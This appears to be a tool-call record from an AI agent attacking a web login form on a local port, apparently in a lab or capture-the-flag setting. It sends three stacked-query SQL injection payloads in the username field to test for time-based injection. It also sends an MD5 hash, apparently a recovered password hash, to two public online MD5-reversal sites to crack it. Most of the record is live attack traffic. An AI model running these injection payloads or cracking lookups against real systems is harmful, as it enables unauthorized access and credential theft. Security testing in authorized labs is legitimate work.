# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"stack_v1","params":{"form":{"password":"x12345678","submit":"submit","username":"admin';SELECT SLEEP(2);-- -"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32938/index.php"},"reason":"堆叠变体1 双分号","tool_name":"do_http_request"},{"identifier":"stack_v2","params":{"form":{"password":"x12345678","submit":"submit","username":"admin';SELECT SLEEP(2)#"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32938/index.php"},"reason":"堆叠变体2 # 注释","tool_name":"do_http_request"},{"identifier":"stack_v3","params":{"form":{"password":"x12345678","submit":"submit","username":"admin' ; SELECT SLEEP(2) -- -"},"max-body-size":128,"method":"POST","timeout":15,"url":"http://127.0.0.1:32938/index.php"},"reason":"堆叠变体3 分号两侧空格","tool_name":"do_http_request"},{"identifier":"lookup_tobtu","params":{"max-body-size":512,"method":"GET","regexp-match":"(?is)(md5|result|not found|password)[^\u003c]{0,120}","timeout":20,"url":"https://www.tobtu.com/md5.php?q=7d39307ae824e70052c0aa16816a9b16"},"reason":"tobtu md5 反查","tool_name":"do_http_request"},{"identifier":"lookup_webmax","params":{"max-body-size":512,"method":"GET","regexp-match":"(?is)(decrypt|result|not found|plaintext)[^\u003c]{0,120}","timeout":20,"url":"https://md5.web-max.ca/?md5=7d39307ae824e70052c0aa16816a9b16"},"reason":"web-max md5 反查","tool_name":"do_http_request"}],"identifier":"stacked_variants_and_lookup"}
```

